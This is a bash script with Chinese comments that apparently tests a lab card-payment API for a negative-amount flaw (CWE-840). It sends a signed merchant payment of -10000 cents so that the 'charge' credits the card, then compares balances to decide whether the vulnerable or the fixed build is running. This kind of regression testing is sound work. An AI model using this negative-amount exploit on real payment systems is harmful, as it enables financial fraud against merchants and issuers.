#!/usr/bin/env bash
# V2 负数与溢出（CWE-840）
# 攻击思路：消费金额传负数 -10000（-100.00 元）。扣负等于加钱。
# 判据：vuln 余额 +100.00；fixed 返回 400「金额必须大于 0」。
set -u
cd "$(dirname "$0")" || exit 1
. ./lib.sh

echo "== V2 负数与溢出 =="
hr
login >/dev/null
CARD=$(ensure_card)
echo "卡号       : $CARD"
ensure_balance "$CARD" 10000

BEFORE=$(balance_of "$CARD")
echo "攻击前余额 : $(yuan "$BEFORE") 元"

CODE_RESP=$(curl -s "$BASE/api/cards/$CARD/pay-code" -H "Authorization: Bearer $TOKEN")
CODE=$(echo "$CODE_RESP" | json_get payCode)
echo "付款码     : $CODE"

ONO="V2$(date +%s)$RANDOM"
SIGN=$(sign_header_terminal 1 T0001 "$ONO" -10000 1)
RESP=$(curl -s -X POST "$BASE/api/merchant/pay/main-scan" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -H "X-Term-Sign: $SIGN" \
  -d "{\"payCode\":\"$CODE\",\"amountCent\":-10000,\"terminalNo\":\"T0001\",\"orderNo\":\"$ONO\"}")
echo "扣款报文   : amountCent=-10000（-100.00 元）"
echo "返回       : $RESP"

AFTER=$(balance_of "$CARD")
echo "攻击后余额 : $(yuan "$AFTER") 元"
hr
DELTA=$((AFTER - BEFORE))
echo "余额变化   : $(yuan "$DELTA") 元"
if [ "$DELTA" -gt 0 ]; then
  echo ">>> 结论：漏洞存在。负金额消费反而给账户加了 $(yuan "$DELTA") 元。"
elif echo "$RESP" | grep -q '必须大于 0\|400'; then
  echo ">>> 结论：已修复。金额符号被拦截。"
else
  echo ">>> 结论：未成功，检查终端号 T0001 是否存在。"
fi